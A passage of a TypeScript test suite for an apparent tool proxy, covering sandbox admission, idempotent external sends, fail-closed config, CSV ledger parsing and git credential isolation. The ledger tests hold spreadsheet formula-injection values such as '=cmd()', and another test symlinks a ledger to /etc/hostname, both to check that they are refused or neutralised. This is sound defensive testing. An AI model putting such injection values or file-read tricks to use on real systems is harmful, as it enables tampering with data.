    const sandbox = new SandboxRunner({ db, log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: tmp("s-"), exec: flaky }) });
    await expect(sandbox.runBlueprint({ ...input, idemKey: "job-a" })).rejects.toMatchObject({ code: "SANDBOX_HOST_ERROR", status: 502 });
    expect(containers.size).toBe(0);
    expect(calls.some((c) => c[0] === "rm")).toBe(true);
    // Another job must not be wedged with 429 SANDBOX_BUSY.
    await expect(sandbox.runBlueprint({ ...input, idemKey: "job-b" })).resolves.toMatchObject({ changedFiles: ["src/a.ts"], launchCount: 1 });
  });

  it("a leftover 'created' container from a mid-copy crash does not occupy a concurrency slot for other jobs (R6-B1)", async () => {
    const db = new ProxyDb(":memory:");
    const repo = gitRepo();
    const { exec, containers } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "ok\n"));
    containers.set("crashed-created", { dir: "unused", base: "unused", state: "created", branch: "" });
    const sandbox = new SandboxRunner({ db, log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: tmp("s-"), exec }) });
    await expect(sandbox.runBlueprint({ ...input, idemKey: "job-after-created" })).resolves.toMatchObject({ changedFiles: ["src/a.ts"], launchCount: 1 });
    expect(containers.has("crashed-created")).toBe(true);
  });

  it("with maxConcurrent=2 and 1 running orphan, two simultaneous callers admit 1 and 429 1 instead of mutually rejecting both (R6-S1)", async () => {
    const db = new ProxyDb(":memory:");
    let release!: () => void;
    const gate = new Promise<void>((r) => (release = r));
    let activeCalls = 0;
    const driver = {
      async activeContainers() {
        activeCalls++;
        // Let both callers reach activeContainers before returning if admission is not serialized.
        await new Promise((r) => setTimeout(r, 15));
        return ["orphan-1"];
      },
      async run(i: SandboxRunInput) {
        await gate;
        return ok({ containerId: i.containerId });
      },
    };
    const sandbox = new SandboxRunner({ db, driver, maxConcurrent: 2 });
    const settledP = Promise.allSettled([
      sandbox.runBlueprint({ ...input, idemKey: "c-1" }),
      sandbox.runBlueprint({ ...input, idemKey: "c-2" }),
    ]);
    // With serialized admission, only 1 activeContainers probe can run at a time; both cannot probe concurrently.
    await new Promise((r) => setTimeout(r, 5));
    expect(activeCalls).toBe(1);
    await new Promise((r) => setTimeout(r, 40));
    release();
    const settled = await settledP;
    expect(settled.filter((s) => s.status === "fulfilled")).toHaveLength(1);
    const rejected = settled.filter((s): s is PromiseRejectedResult => s.status === "rejected");
    expect(rejected).toHaveLength(1);
    expect(rejected[0]!.reason).toMatchObject({ code: "SANDBOX_BUSY", status: 429 });
  });

  it("a DONE row whose container survived a crash is cleaned up on the next call", async () => {
    const db = new ProxyDb(":memory:");
    const cleaned: string[] = [];
    db.insertSandboxJob({ idemKey: input.idemKey, taskId: "sre-1", containerId: "ll-sb-left", startedAt: 1 });
    db.finishSandboxJob(input.idemKey, { status: "DONE", result: ok({ containerId: "ll-sb-left" }), finishedAt: 2 });
    const r = await new SandboxRunner({ db, driver: { run: async () => ok(), cleanup: async (id) => void cleaned.push(id) } }).runBlueprint(input);
    expect(r.candidateSha).toBe("sha-1");
    expect(cleaned).toEqual(["ll-sb-left"]);
  });
});

describe("host command runner (R2-B2)", () => {
  it("a timeout resolves with timedOut/124 instead of rejecting", async () => {
    const r = await defaultExec(process.execPath, ["-e", "setTimeout(() => {}, 5000)"], { timeoutMs: 100 });
    expect(r).toMatchObject({ code: 124, timedOut: true });
  });
  it("a missing binary is a ToolError, oversized output is a ToolError", async () => {
    await expect(defaultExec("definitely-not-a-binary-xyz", [])).rejects.toMatchObject({ code: "SANDBOX_TOOL_MISSING", status: 502 });
    await expect(defaultExec(process.execPath, ["-e", "process.stdout.write('x'.repeat(5000))"], { maxBytes: 1000 })).rejects.toMatchObject({ code: "SANDBOX_OUTPUT_TOO_LARGE" });
  });
  it("output just over V8's string limit is a ToolError as text and readable as binary, never a crash (R4-B2)", async () => {
    // MAX_STRING_LENGTH is 24 bytes below 512 MiB: a tar of exactly that size used to throw inside the close callback.
    const n = bufferConstants.MAX_STRING_LENGTH + 1;
    const big = ["-e", `const b = Buffer.alloc(1 << 20, 120); let left = ${n}; (function w() { while (left > 0) { const c = b.subarray(0, Math.min(left, b.length)); left -= c.length; if (!process.stdout.write(c)) return process.stdout.once("drain", w); } })();`];
    const opts = { maxBytes: 512 * 1024 * 1024, timeoutMs: 60_000 };
    await expect(defaultExec(process.execPath, big, opts)).rejects.toMatchObject({ code: "SANDBOX_OUTPUT_TOO_LARGE", status: 502 });
    const bin = await defaultExec(process.execPath, big, { ...opts, binary: true });
    expect([bin.code, bin.raw.length, bin.stdout]).toEqual([0, n, ""]);
  }, 120_000);
  it("a docker wait timeout becomes 504 SANDBOX_TIMEOUT through the proxy, and the idem row is not left IN_FLIGHT", async () => {
    const repo = gitRepo();
    const { exec } = fakeDocker(() => {});
    const slow: ExecFn = (cmd, args, o) =>
      cmd === "docker" && args[0] === "wait" ? Promise.resolve({ code: 124, stdout: "", stderr: "", raw: Buffer.alloc(0), timedOut: true }) : exec(cmd, args, o);
    const db = new ProxyDb(":memory:");
    const sandbox = new SandboxRunner({ db, log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: tmp("s-"), exec: slow }) });
    const app = createProxyApp({ domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "h" } }, sandbox });
    const res = await app.request("/v1/tools/sandbox_run_blueprint", {
      method: "POST",
      headers: { "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-1", "idempotency-key": "sre-1:sb" },
      body: JSON.stringify({ args: { task_prompt: "fix", owned_paths: ["src/**"] } }),
    });
    expect(res.status).toBe(504);
    expect((await res.json()).error.code).toBe("SANDBOX_TIMEOUT");
    expect(db.db.prepare("SELECT status FROM idem WHERE key='sre-1:sb'").get()).toEqual({ status: "ERROR" });
  });
});

// ------------------------------------------------------------------ live external writes

describe("live external writes never repeat after a crash (M3)", () => {
  it("a send that died mid-call answers 409 OUTCOME_UNKNOWN on retry instead of sending twice", async () => {
    let t = 0;
    let sends = 0;
    const db = new ProxyDb(":memory:");
    const app = createProxyApp({
      domain: "finance",
      db,
      clock: () => t,
      vault: new Vault({ DINGTALK_APP_KEY: "k-12345678", DINGTALK_APP_SECRET: "s-12345678" }),
      approvalSecret: SECRET,
      callers: { tok: { name: "host-finance" } },
      dingtalkSender: {
        async send() {
          sends++;
          throw new TypeError("socket hang up"); // outcome unknown
        },
      },
    });
    const args = { to: "v", text: "hi" };
    const headers = {
      "content-type": "application/json",
      authorization: "Bearer tok",
      "x-task-id": "ap-1",
      "idempotency-key": "ap-1:d1",
      "x-outbox-id": "ob-1",
      "x-approval-proof": approvalProof(SECRET, { domain: "finance", taskId: "ap-1", outboxId: "ob-1", tool: "dingtalk_send_message", args }, { now: 0, ttlMs: 10 * 60_000 }),
    };
    expect((await app.request("/v1/tools/dingtalk_send_message", { method: "POST", headers, body: JSON.stringify({ args }) })).status).toBe(500);
    t += 60_000; // past the proxy's in-flight timeout
    const retry = await app.request("/v1/tools/dingtalk_send_message", { method: "POST", headers, body: JSON.stringify({ args }) });
    expect(retry.status).toBe(409);
    expect((await retry.json()).error.code).toBe("OUTCOME_UNKNOWN");
    expect(sends).toBe(1);
  });

  it("a 5xx from the external system keeps the intent: the retry answers OUTCOME_UNKNOWN; a 4xx releases it (R2-M7)", async () => {
    let status = 502;
    let sends = 0;
    const db = new ProxyDb(":memory:");
    const app = createProxyApp({
      domain: "finance",
      db,
      vault: new Vault({ DINGTALK_APP_KEY: "k-12345678", DINGTALK_APP_SECRET: "s-12345678" }),
      approvalSecret: SECRET,
      callers: { tok: { name: "h" } },
      dingtalkSender: {
        async send() {
          sends++;
          if (status) throw new (await import("../src/index.js")).ToolError("DINGTALK_SEND_ERROR", "x", status);
          return { messageId: "m-1" };
        },
      },
    });
    const call = (key: string) => {
      const args = { to: "v", text: key };
      return app.request("/v1/tools/dingtalk_send_message", {
        method: "POST",
        headers: {
          "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "ap-1", "idempotency-key": key, "x-outbox-id": "ob",
          "x-approval-proof": approvalProof(SECRET, { domain: "finance", taskId: "ap-1", outboxId: "ob", tool: "dingtalk_send_message", args }),
        },
        body: JSON.stringify({ args }),
      });
    };
    expect((await call("k5")).status).toBe(502);
    expect(db.beginExternal("k5", 0).kind).toBe("unknown");
    status = 400;
    expect((await call("k4")).status).toBe(400);
    expect(db.beginExternal("k4", 0).kind).toBe("fresh");
    expect(sends).toBe(2);
  });

  it("Gitee: a missing remote head SHA is not reported as a match; fixture merge refuses PRs without a recorded SHA", async () => {
    const db = new ProxyDb(":memory:");
    const live = createLiveGiteeAdapter({
      owner: "o", repo: "r",
      fetch: (async () => new Response(JSON.stringify({ number: 5, html_url: "u" }), { status: 201 })) as typeof fetch,
    });
    const created = await live.createPullRequest({ title: "t", branch: "ll/b", candidateSha: "a".repeat(40), idemKey: "c1", now: 0, token: "t", world: db });
    expect(created.headShaMatches).toBe(false);
    const fx = createFixtureGiteeAdapter();
    await fx.createPullRequest({ title: "t", branch: "b", idemKey: "c2", now: 0, token: "t", world: db });
    const n = (await fx.listPullRequests({ world: db })).prs.find((p) => !p.candidateSha)!.number;
    await expect(fx.mergePullRequest({ prNumber: n, candidateSha: "x", idemKey: "m1", now: 0, token: "t", world: db })).rejects.toMatchObject({ code: "HEAD_SHA_MISMATCH" });
  });

  it("DingTalk batchSend 200 with invalid/rate-limited recipients is a failure, not a send", async () => {
    const sender = createLiveDingTalkSender({
      fetch: (async (url: any) =>
        String(url).endsWith("/accessToken")
          ? new Response(JSON.stringify({ accessToken: "t", expireIn: 7200 }))
          : new Response(JSON.stringify({ processQueryKey: "q", invalidStaffIdList: ["v"] }))) as typeof fetch,
    });
    await expect(sender.send({ to: "v", text: "x", appKey: "k", appSecret: "s" })).rejects.toMatchObject({ code: "DINGTALK_SEND_PARTIAL_FAILURE" });
  });

  it("git_merge_pr rejects a non-positive pr_number and unknown merge methods before calling out", async () => {
    const db = new ProxyDb(":memory:");
    const app = createProxyApp({ domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "h" } } });
    for (const args of [{ pr_number: 0, candidateSha: "s" }, { pr_number: "abc", candidateSha: "s" }, { pr_number: 3, candidateSha: "s", merge_method: "force" }]) {
      const res = await app.request("/v1/tools/git_merge_pr", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: "Bearer tok",
          "x-task-id": "sre-1",
          "idempotency-key": `k-${JSON.stringify(args)}`,
          "x-outbox-id": "o",
          "x-approval-proof": approvalProof(SECRET, { domain: "tech", taskId: "sre-1", outboxId: "o", tool: "git_merge_pr", args, artifactHash: "s" }),
        },
        body: JSON.stringify({ args }),
      });
      expect(res.status).toBe(400);
    }
  });
});

describe("startup config fails closed (B7)", () => {
  const live = { APPROVAL_SECRET: "a".repeat(32), ADMIN_TOKEN: "b".repeat(32), PROXY_HOST_TOKEN: "llht_x".padEnd(40, "h"), INTERNAL_TOKEN: "i".repeat(32) };
  it.each([
    [{ PROXY_DOMAIN: "tech", GITEE_MODE: "live", GITEE_OWNER: "o", GITEE_REPO: "r", ...live }, /GIT_TOKEN/],
    [{ PROXY_DOMAIN: "tech", TECH_SANDBOX_MODE: "docker", ...live }, /SANDBOX_IMAGE/],
    [{ PROXY_DOMAIN: "tech", TECH_SANDBOX_MODE: "docker", SANDBOX_IMAGE: "i", SANDBOX_REPO_ROOT: "/r", SANDBOX_NETWORK: "n", SANDBOX_LLM_BASE_URL: "http://llm:1/v1", ...live }, /SANDBOX_LLM_ALLOWED_HOSTS/],
    [{ PROXY_DOMAIN: "finance", FINANCE_DATA_MODE: "live", FINANCE_LEDGER_DIR: "/l", ...live, PROXY_HOST_TOKEN: "dev-host-token-finance" }, /PROXY_HOST_TOKEN/],
    [{ PROXY_DOMAIN: "finance", FINANCE_DATA_MODE: "live", FINANCE_LEDGER_DIR: "/l", ...live, INTERNAL_TOKEN: "change-me-internal" }, /INTERNAL_TOKEN/],
    [{ PROXY_DOMAIN: "finance", FINANCE_DATA_MODE: "live", ...live }, /FINANCE_LEDGER_DIR/],
    [{ PROXY_DOMAIN: "finance", FINANCE_DINGTALK_MODE: "live", DINGTALK_APP_KEY: "k", ...live }, /DINGTALK_APP_SECRET/],
    [{ PROXY_DOMAIN: "finance", FINANCE_DINGTALK_MODE: "live", DINGTALK_APP_KEY: "k", DINGTALK_APP_SECRET: "s", APPROVAL_SECRET: "dev-approval-secret", ADMIN_TOKEN: "x" }, /APPROVAL_SECRET/],
    [{ PROXY_DOMAIN: "tech", GITEE_MODE: "Live" }, /GITEE_MODE must be/],
    [{ PROXY_DOMAIN: "tech", GITEE_AUTO_APPROVE_PR: "yes" }, /GITEE_AUTO_APPROVE_PR must be/],
    [{ PROXY_DOMAIN: "tech", GITEE_MODE: "live", GITEE_OWNER: "o", GITEE_REPO: "r", GIT_TOKEN: "t", GITEE_GIT_URL: "https://u:p@gitee.com/o/r.git", ...live }, /must not embed credentials/],
    [{ PROXY_DOMAIN: "tech", GITEE_MODE: "live", GITEE_OWNER: "o", GITEE_REPO: "r", GIT_TOKEN: "t", GITEE_GIT_URL: "https://gitee.com/o/r.git?access_token=abc", ...live }, /query or fragment/],
    [{ PROXY_DOMAIN: "tech", GITEE_MODE: "live", GITEE_OWNER: "o", GITEE_REPO: "r", GIT_TOKEN: "t", GITEE_GIT_URL: "https://gitee.com/o/r.git#frag", ...live }, /query or fragment/],
    [{ PROXY_DOMAIN: "tech", GITEE_ALLOWED_BRANCH_PREFIXES: "ll" }, /invalid/],
    [{ PROXY_DOMAIN: "tech", GITEE_ALLOWED_BRANCH_PREFIXES: "ll/," }, /invalid/],
    [{ PROXY_DOMAIN: "tech", GITEE_ALLOWED_BRANCH_PREFIXES: "./" }, /invalid/],
    [{ PROXY_DOMAIN: "tech", GITEE_ALLOWED_BRANCH_PREFIXES: "ll//.a/" }, /invalid/],
    [{ PROXY_DOMAIN: "tech", GITEE_ALLOWED_BRANCH_PREFIXES: "ll/a.lock/" }, /invalid/],
    [{ PROXY_DOMAIN: "tech", SANDBOX_ALLOWED_BASE_BRANCHES: "master," }, /SANDBOX_ALLOWED_BASE_BRANCHES entry invalid/],
    [{ PROXY_DOMAIN: "tech", SANDBOX_ALLOWED_BASE_BRANCHES: "release/**" }, /SANDBOX_ALLOWED_BASE_BRANCHES entry invalid/],
    [{ PROXY_DOMAIN: "tech", SANDBOX_ALLOWED_BASE_BRANCHES: "ll/.hidden/*" }, /SANDBOX_ALLOWED_BASE_BRANCHES entry invalid/],
    [{ PROXY_DOMAIN: "tech", SANDBOX_ALLOWED_BASE_BRANCHES: "-bad" }, /SANDBOX_ALLOWED_BASE_BRANCHES entry invalid/],
  ])("%j refuses to start", (env, msg) => {
    expect(() => resolveProxyEnv(env)).toThrow(msg);
  });

  it("GITEE_AUTO_APPROVE_PR defaults to disabled and only enables when explicitly set; SANDBOX_ALLOWED_BASE_BRANCHES parses exact and prefix/* patterns", () => {
    expect(resolveProxyEnv({ PROXY_DOMAIN: "tech" }).giteeAutoApprovePr).toBe(false);
    expect(resolveProxyEnv({ PROXY_DOMAIN: "tech", GITEE_AUTO_APPROVE_PR: "disabled" }).giteeAutoApprovePr).toBe(false);
    expect(resolveProxyEnv({ PROXY_DOMAIN: "tech", GITEE_AUTO_APPROVE_PR: "enabled" }).giteeAutoApprovePr).toBe(true);
    expect(resolveProxyEnv({ PROXY_DOMAIN: "tech" }).sandboxAllowedBaseBranches).toEqual([]);
    expect(resolveProxyEnv({ PROXY_DOMAIN: "tech", SANDBOX_ALLOWED_BASE_BRANCHES: "master, main, release/*" }).sandboxAllowedBaseBranches).toEqual([
      "master",
      "main",
      "release/*",
    ]);
  });

  it("a live integration gets no mock secret; fixture ones still do", () => {
    const conf = resolveProxyEnv({ PROXY_DOMAIN: "finance", FINANCE_DINGTALK_MODE: "live", DINGTALK_APP_KEY: "k-live-123", DINGTALK_APP_SECRET: "s-live-123", ...live });
    const vault = Vault.fromEnv("finance", { DINGTALK_APP_KEY: "k-live-123" }, { mockFallback: conf.mockFallback });
    expect(() => vault.get("DINGTALK_APP_SECRET")).toThrow(/not configured/);
    expect(vault.get("ERP_API_KEY")).toBeTruthy();
    expect(() => Vault.fromEnv("tech", {}).get("GIT_TOKEN")).toThrow(/not configured/);
  });
});

describe("CSV/TSV ledger edge cases (M5)", () => {
  const ledger = (files: Record<string, string>) => {
    const dir = tmp("ledger-");
    for (const [n, c] of Object.entries(files)) writeFileSync(join(dir, n), c);
    return createFileFinanceLedger(dir);
  };
  it("parses formatted amounts and keeps inner quotes literal", () => {
    const l = ledger({ "purchase_orders.csv": '采购单号,品名,采购金额\nPO-1,27" 显示器,"1,280.00"\nPO-2,桌子,¥3600\nPO-3,椅子,\"￥ 1,200 元\"\n' });
    expect(l.getPurchaseOrder("PO-1")).toMatchObject({ item: '27" 显示器', amount_cny: 1280 });
    expect(l.getPurchaseOrder("PO-2")!.amount_cny).toBe(3600);
    expect(l.getPurchaseOrder("PO-3")!.amount_cny).toBe(1200);
  });
  it("an unparseable amount is a 500, not a silent 0; duplicates are refused", () => {
    const l = ledger({ "purchase_orders.csv": "po_id,amount_cny\nPO-1,abc\nPO-2,1\nPO-2,2\n" });
    expect(() => l.getPurchaseOrder("PO-1")).toThrow(expect.objectContaining({ code: "LEDGER_INVALID_DATA" }));
    expect(() => l.getPurchaseOrder("PO-2")).toThrow(expect.objectContaining({ code: "LEDGER_DUPLICATE" }));
  });
  it("reads .tsv even when the header contains commas, neutralises formulas, hides paths", () => {
    const l = ledger({ "vendors.tsv": "供应商\t联系人\t钉钉ID\t备注, 说明, 其他\nACME\t=HYPERLINK(\"x\")\text_1\ta, b\n" });
    expect(l.lookupVendor("ACME")).toMatchObject({ dingtalk_id: "ext_1", contact: "'=HYPERLINK(\"x\")" });
    const empty = createFileFinanceLedger(tmp("ledger-"));
    expect(() => empty.getPurchaseOrder("x")).toThrow(expect.objectContaining({ code: "LEDGER_NOT_FOUND", message: expect.not.stringContaining(tmpdir()) }));
  });
  it("signed and formatted amounts parse; keys starting with -/@ are found; only display fields are neutralised (R2-M3)", () => {
    const l = ledger({ "purchase_orders.csv": 'po_id,vendor,amount_cny\n-PO-1,=cmd(),"-1,280.00"\n@PO-2,ok,-¥500\nPO-3,ok,"+1,280.00"\n' });
    expect(l.getPurchaseOrder("-PO-1")).toMatchObject({ po_id: "-PO-1", vendor: "'=cmd()", amount_cny: -1280 });
    expect(l.getPurchaseOrder("@PO-2")!.amount_cny).toBe(-500);
    expect(l.getPurchaseOrder("PO-3")!.amount_cny).toBe(1280);
  });
  it.skipIf(process.platform === "win32")("refuses a symlinked ledger file", () => {
    const dir = tmp("ledger-");
    symlinkSync("/etc/hostname", join(dir, "vendors.csv"));
    expect(() => createFileFinanceLedger(dir).lookupVendor("x")).toThrow(expect.objectContaining({ code: "LEDGER_UNSAFE_FILE" }));
  });
});

describe("Gitee live e2e fixes & agy review hardening (G-B1..G-S4)", () => {
  const git = (cwd: string, args: string[]) =>
    execFileSync("git", ["-c", "commit.gpgsign=false", "-c", "user.name=t", "-c", "user.email=t@t", "-C", cwd, ...args], {
      encoding: "utf8",
    }).trim();

  function bareAndClone() {
    const bare = tmp("bare-");
    execFileSync("git", ["init", "--bare", "-b", "main", bare]);
    const local = gitRepo();
    git(local, ["remote", "add", "origin", bare]);
    git(local, ["push", "-u", "origin", "main"]);
    return { bare, local };
  }

  function gitConfigEntries(env: Record<string, string>) {
    const n = Number(env.GIT_CONFIG_COUNT ?? 0);
    const out: Record<string, string> = {};
    for (let i = 0; i < n; i++) out[env[`GIT_CONFIG_KEY_${i}`]!] = env[`GIT_CONFIG_VALUE_${i}`]!;
    return out;
  }

  it("gitRemoteAuthEnv isolates global/system gitconfig, blocks URL-scoped helpers, rejects query/fragment (G-M3, G-S3)", () => {
    expect(deriveGiteeGitUrl("acme", "shop", "https://gitee.com/api/v5")).toBe("https://gitee.com/acme/shop.git");
    expect(deriveGiteeGitUrl("acme", "shop", "")).toBe("https://gitee.com/acme/shop.git");
    expect(deriveGiteeGitUrl("acme", "shop", "https://gitee.internal:8443/api/v5/")).toBe("https://gitee.internal:8443/acme/shop.git");
    expect(() => deriveGiteeGitUrl("acme", "shop", "https://gitee.com/api/v5?k=v")).toThrow(/query or fragment/);

    const secret = "gitee_pat_super+secret/12345";
    const { env, secrets } = gitRemoteAuthEnv("https://gitee.com/acme/shop.git", secret);
    const expectedB64 = Buffer.from(`oauth2:${secret}`, "utf8").toString("base64");
    expect(env.GIT_TERMINAL_PROMPT).toBe("0");
    expect(env.GCM_INTERACTIVE).toBe("never");
    expect(env.GIT_ASKPASS).toBeUndefined();
    expect(env.GIT_CONFIG_NOSYSTEM).toBe("1");
    expect(env.GIT_CONFIG_GLOBAL).toBe(process.platform === "win32" ? "NUL" : "/dev/null");
    const cfg = gitConfigEntries(env);
    expect(cfg["credential.helper"]).toBe("");
    expect(cfg["core.askPass"]).toBe("");
    expect(cfg["credential.https://gitee.com.helper"]).toBe("");
    expect(cfg["credential.https://gitee.com/.helper"]).toBe("");
    expect(cfg["credential.https://gitee.com/acme/shop.git.helper"]).toBe("");
    expect(cfg["http.https://gitee.com/.extraHeader"]).toBe(`Authorization: Basic ${expectedB64}`);
    expect(secrets).toEqual([secret, Buffer.from(secret, "utf8").toString("base64"), expectedB64]);

    // Real git check: URL-scoped credential.https://gitee.com.helper in .git/config is actually overridden to empty
    const repo = gitRepo();
    git(repo, ["config", "credential.https://gitee.com.helper", "store"]);
    expect(git(repo, ["config", "--get-urlmatch", "credential.helper", "https://gitee.com/acme/shop.git"])).toBe("store");
    const effective = execFileSync(
      "git",
      ["-C", repo, "config", "--get-urlmatch", "credential.helper", "https://gitee.com/acme/shop.git"],
      { encoding: "utf8", env: { ...process.env, ...env } },
    ).trim();
    expect(effective).toBe("");

    // Reject query/fragment and embedded credentials
    expect(() => gitRemoteAuthEnv("https://gitee.com/acme/shop.git?access_token=abc", secret)).toThrow(/query or fragment/);
    expect(() => gitRemoteAuthEnv("https://gitee.com/acme/shop.git#frag", secret)).toThrow(/query or fragment/);
    expect(() => gitRemoteAuthEnv("https://u:p@gitee.com/acme/shop.git", secret)).toThrow(/credentials/);

    // Custom username override
    const custom = gitRemoteAuthEnv("https://gitee.com/acme/shop.git", secret, "bot-user");
    expect(gitConfigEntries(custom.env)["http.https://gitee.com/.extraHeader"]).toBe(
      `Authorization: Basic ${Buffer.from(`bot-user:${secret}`, "utf8").toString("base64")}`,
    );

    // G-S2 & G-S3: check-ref-format edge cases & forbidden sandbox env vars
    for (const bad of ["@", "HEAD", "head", "ll/.hidden", "ll/a.lock/b", "ll/a:b", "refs/heads/ll/x", "-ll/x", "ll/a..b"]) {
      expect(() => assertSafeBranchName(bad)).toThrow(expect.objectContaining({ code: "BAD_ARGS", status: 400 }));
    }
    expect(() => assertZeroSecretSandboxEnv({ GIT_CONFIG_VALUE_0: "x" })).toThrow(/GIT_CONFIG_/);
    expect(() => assertZeroSecretSandboxEnv({ GIT_ASKPASS: "echo" })).toThrow(/GIT_ASKPASS/);
  });

  it("createPullRequest pushes verified candidateSha, enforces ll/ prefix & base existence, and keeps external_intents on push/post-push errors (G-B2, G-M1, G-M5)", async () => {
    const { bare, local } = bareAndClone();
    const db = new ProxyDb(":memory:");
    const { exec: dkExec } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 42;\n"));
    const sb = await new SandboxRunner({
      db,
      log: () => {},
      driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: local, scratchDir: tmp("sb-scratch-"), exec: dkExec, remoteSync: { remoteUrl: bare, getToken: () => "tok-sync" } }),
    }).runBlueprint({ ...input, baseRef: "main" });

    // G4-S4: the ll.branch container label flows through collect -> sandbox_jobs -> sandboxEvidence
    expect(sb.baseBranch).toBe("main");
    expect(db.sandboxEvidence(input.taskId, sb.candidateSha)?.baseBranch).toBe("main");

    // Confirm candidateSha is only in local refs/ll-sandbox/* and not yet in bare remote
    expect(git(bare, ["branch", "--list", "ll/fix-42"])).toBe("");

    let pushedBeforePost = false;
    let failPostWith400 = false;
    const gitee = createLiveGiteeAdapter({
      owner: "acme",
      repo: "shop",
      repoRoot: local,
      remoteUrl: bare,
      fetch: (async (url: any, init: any) => {
        if ((init?.method ?? "GET") === "POST" && String(url).endsWith("/pulls")) {
          const remoteSha = git(bare, ["rev-parse", "refs/heads/ll/fix-42"]);
          pushedBeforePost = remoteSha === sb.candidateSha;
          if (failPostWith400) {
            return new Response(JSON.stringify({ message: "title is invalid" }), { status: 400 });
          }
          return new Response(
            JSON.stringify({ number: 7, html_url: "https://gitee.com/acme/shop/pulls/7", head: { ref: "ll/fix-42", sha: remoteSha } }),
            { status: 201 },
          );
        }
        return new Response("not found", { status: 404 });
      }) as typeof fetch,
    });
    const app = createProxyApp({ domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "host-tech" } }, gitee });
    const callCreate = (key: string, args: Record<string, unknown>, taskId = input.taskId) =>
      app.request("/v1/tools/git_create_pr", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: "Bearer tok",
          "x-task-id": taskId,
          "idempotency-key": key,
          "x-outbox-id": `ob-${key}`,
          "x-approval-proof": approvalProof(SECRET, {
            domain: "tech",
            taskId,
            outboxId: `ob-${key}`,
            tool: "git_create_pr",
            args,
            artifactHash: typeof args.candidateSha === "string" ? args.candidateSha : undefined,
          }),
        },
        body: JSON.stringify({ args }),
      });

    // G-B2: refuse pushing to main (even when base defaults to master), master (even when base="dev"), and non-ll/ branches
    for (const [idx, badArgs] of [
      ["main-default-base", { title: "t", branch: "main", diff: "d", candidateSha: sb.candidateSha }],
      ["master-dev-base", { title: "t", branch: "master", base: "dev", diff: "d", candidateSha: sb.candidateSha }],
      ["no-prefix", { title: "t", branch: "feature/x", base: "main", diff: "d", candidateSha: sb.candidateSha }],
      ["missing-remote-base", { title: "t", branch: "ll/bad-base", base: "no-such-base", diff: "d", candidateSha: sb.candidateSha }],
    ] as const) {
      const r = await callCreate(`k-bad-${idx}`, badArgs);
      expect(r.status).toBe(400);
      expect(db.beginExternal(`k-bad-${idx}`, 0).kind).toBe("fresh");
    }
    // Confirm missing-remote-base did NOT push ll/bad-base to bare remote
    expect(git(bare, ["branch", "--list", "ll/bad-base"])).toBe("");

    // G-M5: short SHA -> 400; commit with no DONE sandbox record for this task -> 403 UNVERIFIED_CANDIDATE
    const rShort = await callCreate("k-short", { title: "t", branch: "ll/short", base: "main", diff: "d", candidateSha: sb.candidateSha.slice(0, 7) });
    expect(rShort.status).toBe(400);
    const localInitSha = git(local, ["rev-parse", "HEAD"]);
    const rUnverified = await callCreate("k-unverified", { title: "t", branch: "ll/unverified", base: "main", diff: "d", candidateSha: localInitSha });
    expect(rUnverified.status).toBe(403);
    expect((await rUnverified.json()).error.code).toBe("UNVERIFIED_CANDIDATE");
    const rWrongTask = await callCreate("k-wrong-task", { title: "t", branch: "ll/wrong-task", base: "main", diff: "d", candidateSha: sb.candidateSha }, "other-task");
    expect(rWrongTask.status).toBe(403);

    // G-B2: push succeeds, then POST /pulls fails with 400 -> external_intents is KEPT (not abandoned as zero-write)
    failPostWith400 = true;
    const rPostFail = await callCreate("k-post-fail", { title: "fix 42", branch: "ll/fix-42", base: "main", diff: "d", candidateSha: sb.candidateSha });
    expect(rPostFail.status).toBe(400);
    expect(pushedBeforePost).toBe(true);
    expect(db.beginExternal("k-post-fail", 0).kind).toBe("unknown");

    // Happy path with a fresh key (same SHA is up-to-date on remote)
    failPostWith400 = false;
    const rOk = await callCreate("k-push-ok", { title: "fix 42", branch: "ll/fix-42", base: "main", diff: "d", candidateSha: sb.candidateSha });
    expect(rOk.status).toBe(200);
    expect((await rOk.json()).result).toMatchObject({ number: 7, candidateSha: sb.candidateSha, headSha: sb.candidateSha, headShaMatches: true });

    // Non-force push rejects divergent commit on ll/fix-42 with 409 and releases external_intents (nothing written on remote)
    const { exec: dkExec2 } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 99;\n"));
    const sb2 = await new SandboxRunner({
      db,
      log: () => {},
      driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: local, scratchDir: tmp("sb-scratch-"), exec: dkExec2, remoteSync: { remoteUrl: bare, getToken: () => "tok-sync" } }),
    }).runBlueprint({ ...input, idemKey: "sre-1:sb2", baseRef: "main" });
    const rDivergent = await callCreate("k-divergent", { title: "divergent", branch: "ll/fix-42", base: "main", diff: "d", candidateSha: sb2.candidateSha });
    expect(rDivergent.status).toBe(409);
    expect((await rDivergent.json()).error.code).toBe("GIT_PUSH_REJECTED");
    expect(db.beginExternal("k-divergent", 0).kind).toBe("fresh");

    // G2-M3: when repoRoot is configured, omitting candidateSha is refused (cannot bypass push / UNVERIFIED_CANDIDATE)
    const rNoSha = await callCreate("k-no-sha", { title: "no sha", branch: "ll/no-sha", base: "main", diff: "d" });
    expect(rNoSha.status).toBe(400);
    expect(git(bare, ["branch", "--list", "ll/no-sha"])).toBe("");

    // G2-M4: ls-remote suffix tail-match must NOT treat `foo/refs/heads/nonexistent` as `refs/heads/nonexistent`
    git(local, ["push", bare, `HEAD:refs/heads/foo/refs/heads/nonexistent`]);
    const rTailBase = await callCreate("k-tail-base", { title: "tail", branch: "ll/tail-base", base: "nonexistent", diff: "d", candidateSha: sb.candidateSha });
    expect(rTailBase.status).toBe(400);
    expect(git(bare, ["branch", "--list", "ll/tail-base"])).toBe("");

    // G3-M4: a sandbox run on an unrelated branch (carrying a protected-file change) cannot open a PR into main
    git(local, ["checkout", "-qb", "side"]);
